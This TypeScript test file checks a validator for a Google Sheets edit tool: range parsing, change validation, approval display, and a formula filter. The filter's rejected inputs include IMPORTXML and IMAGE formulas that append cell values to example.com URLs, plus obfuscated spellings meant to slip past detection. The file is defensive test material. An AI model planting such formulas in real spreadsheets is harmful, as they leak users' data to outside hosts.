import { describe, expect, it } from 'vitest'
import {
  GOOGLE_SHEETS_CELL_MAX_UNITS,
  GOOGLE_SHEETS_EDIT_MAX_CHANGES,
  GOOGLE_SHEETS_EDIT_TOOL_NAME,
  GOOGLE_SHEETS_REFUSAL_TEXT,
  isAllowedSheetsFormula,
  parseSheetsArea,
  readSheetsApprovalView,
  validateSheetsEditChanges,
} from '#shared/utils/google-sheets-edit'
import {
  GOOGLE_TOOL_PROPERTIES,
  isGoogleWriteToolName,
} from '#shared/utils/google-tool-approvals'
import {
  findGoogleCatalogTool,
  isGoogleToolAlwaysAllowable,
} from '#shared/utils/google-tool-catalog'

const SET_CELL = {
  type: 'set_cell',
  tab: 'Hours',
  cell: 'D4',
  before: '4.5',
  after: '5',
}

function refusalOf(changes: unknown): string {
  const result = validateSheetsEditChanges(changes)

  return result.ok ? '' : result.message
}

describe('the Google Sheets edit tool', () => {
  it('is a write that takes Always allow only on the own client', () => {
    const name = GOOGLE_SHEETS_EDIT_TOOL_NAME

    expect(isGoogleWriteToolName(name)).toBe(true)
    expect(GOOGLE_TOOL_PROPERTIES[name]?.returnsGoogleContent).toBe(false)
    expect(findGoogleCatalogTool(name)).toMatchObject({
      kind: 'write',
      client: 'besidka',
      flag: 'google.docs-edit',
    })
    expect(isGoogleToolAlwaysAllowable(name)).toBe(false)
    expect(isGoogleToolAlwaysAllowable(name, 'besidka')).toBe(false)
    expect(isGoogleToolAlwaysAllowable(name, 'byo')).toBe(true)
  })
})

describe('parseSheetsArea', () => {
  it.each([
    ['B4', { startRow: 3, endRow: 4, startColumn: 1, endColumn: 2 }],
    ['$b$4', { startRow: 3, endRow: 4, startColumn: 1, endColumn: 2 }],
    ['B4:D9', { startRow: 3, endRow: 9, startColumn: 1, endColumn: 4 }],
    ['D9:B4', { startRow: 3, endRow: 9, startColumn: 1, endColumn: 4 }],
    ['D2:D', { startRow: 1, startColumn: 3, endColumn: 4 }],
    ['D:F', { startRow: 0, startColumn: 3, endColumn: 6 }],
    ['AA1', { startRow: 0, endRow: 1, startColumn: 26, endColumn: 27 }],
  ])('reads %s', (range, area) => {
    expect(parseSheetsArea(range)).toEqual(area)
  })

  it.each([
    '', 'D', '4', 'D0', 'Hours!D4', '2:5', 'A1:B2:C3', 'ZZZZ1', 'A99999999',
    'D:4',
  ])('refuses %s', (range) => {
    expect(parseSheetsArea(range)).toBeNull()
  })
})

describe('isAllowedSheetsFormula', () => {
  it.each([
    '=SUM(D2:D70)',
    '=sum(D2:D70)*1.2',
    '=A1+B1',
    '=IF(A1="say ""hi"" (now)", "x(", \'My tab (1)\'!B2)',
    '=IFERROR(VLOOKUP(A2, Data!A:C, 3, FALSE), "")',
    '=CEILING.MATH(A1)',
    '=(A1+B1)/(C1-2)*50%',
    '=SUM({1,2;3,4})',
  ])('allows %s', (formula) => {
    expect(isAllowedSheetsFormula(formula)).toBe(true)
  })

  it.each([
    '=IMPORTXML("https://example.com?x="&A1, "//a")',
    '=importdata("https://example.com")',
    '=IMPORTDATA ("https://example.com")',
    '=IMPORTDATA\n("https://example.com")',
    '=IMAGE("https://example.com/"&A1)',
    '=HYPERLINK("https://example.com", "Total")',
    '=IMPORTRANGE("key", "A1")',
    '=GOOGLEFINANCE("GOOG")',
    '=GOOGLETRANSLATE(A1, "en", "pl")',
    '=SUM(IMPORTDATA("https://example.com"))',
    '=LAMBDA(x, x)(1)',
    '=INDIRECT("A1")',
    '=MY_SCRIPT(A1)',
    '=\'a"\'!A1 & IMPORTDATA(\'b"\'!A1)',
    '="a\'" & IMPORTDATA("b\'")',
    '="open & IMPORTDATA(A1)',
    '=ＩＭＰＯＲＴＤＡＴＡ("https://example.com")',
    '=IMPORTXML\u00AD(A1, B1)',
    '=IMPORTXML\u180E(A1, B1)',
    '=IMPORTXML/**/(A1, B1)',
    '={IMAGE}("https://example.com")',
    '=',
  ])('refuses %s', (formula) => {
    expect(isAllowedSheetsFormula(formula)).toBe(false)
  })
})

describe('validateSheetsEditChanges', () => {
  it('normalizes a cell, a range and the automatic format', () => {
    const result = validateSheetsEditChanges([
      { ...SET_CELL, cell: ' $d$4 ' },
      { type: 'set_format', tab: 'Hours', range: 'd2:d', format: 'automatic' },
    ])

    expect(result).toEqual({
      ok: true,
      value: [
        {
          type: 'set_cell',
          tab: 'Hours',
          cell: 'D4',
          row: 3,
          column: 3,
          before: '4.5',
          after: '5',
        },
        {
          type: 'set_format',
          tab: 'Hours',
          range: 'D2:D',
          area: { startRow: 1, startColumn: 3, endColumn: 4 },
          format: 'General',
        },
      ],
    })
  })

  it.each([
    ['no changes', [], GOOGLE_SHEETS_REFUSAL_TEXT.noChanges],
    ['an unknown type', [{ ...SET_CELL, type: 'clear' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.noChanges],
    ['no tab', [{ ...SET_CELL, tab: ' ' }], GOOGLE_SHEETS_REFUSAL_TEXT.badTab],
    ['a range as a cell', [{ ...SET_CELL, cell: 'D4:D5' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.badCell],
    ['a number value', [{ ...SET_CELL, after: 5 }],
      GOOGLE_SHEETS_REFUSAL_TEXT.notText],
    ['a value that is too long',
      [{ ...SET_CELL, after: 'x'.repeat(GOOGLE_SHEETS_CELL_MAX_UNITS + 1) }],
      GOOGLE_SHEETS_REFUSAL_TEXT.valueTooLong],
    ['an invisible character', [{ ...SET_CELL, after: 'a\u202Eb' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.unsafeText],
    ['the same value', [{ ...SET_CELL, after: '4.5' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.sameValue],
    ['a formula that loads data',
      [{ ...SET_CELL, after: '=IMPORTDATA("https://example.com")' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.badFormula],
    ['the same cell twice',
      [SET_CELL, { ...SET_CELL, tab: 'hours', cell: '$D4', after: '6' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.sameCell],
    ['a bad range',
      [{ type: 'set_format', tab: 'Hours', range: '2:5', format: '0.00' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.badRange],
    ['an empty format',
      [{ type: 'set_format', tab: 'Hours', range: 'D:D', format: ' ' }],
      GOOGLE_SHEETS_REFUSAL_TEXT.badFormat],
  ])('refuses %s', (_name, changes, message) => {
    expect(refusalOf(changes)).toContain(message)
  })

  it('refuses too many changes and names the change that is wrong', () => {
    const many = Array.from(
      { length: GOOGLE_SHEETS_EDIT_MAX_CHANGES + 1 },
      (_item, index) => ({ ...SET_CELL, cell: `D${index + 1}` }),
    )

    expect(refusalOf(many)).toBe(GOOGLE_SHEETS_REFUSAL_TEXT.tooManyChanges)
    expect(refusalOf([SET_CELL, { ...SET_CELL, cell: 'x' }]))
      .toMatch(/^Change 2: /)
  })
})

describe('readSheetsApprovalView', () => {
  it('shows every change of a call the tool would run', () => {
    expect(readSheetsApprovalView(GOOGLE_SHEETS_EDIT_TOOL_NAME, {
      fileId: 'f_1',
      changes: [
        SET_CELL,
        { type: 'set_format', tab: 'Hours', range: 'D2:D', format: '0.00' },
      ],
    })).toEqual({
      kind: 'sheets-edit',
      changes: [
        { type: 'set_cell', place: 'Hours, D4', before: '4.5', after: '5' },
        { type: 'set_format', place: 'Hours, D2:D', before: '', after: '0.00' },
      ],
    })
  })

  it('is null for another tool and for a call that would be refused', () => {
    expect(readSheetsApprovalView('google__docs_edit', { changes: [SET_CELL] }))
      .toBeNull()
    expect(readSheetsApprovalView(GOOGLE_SHEETS_EDIT_TOOL_NAME, {
      changes: [{ ...SET_CELL, cell: '' }],
    })).toBeNull()
  })
})
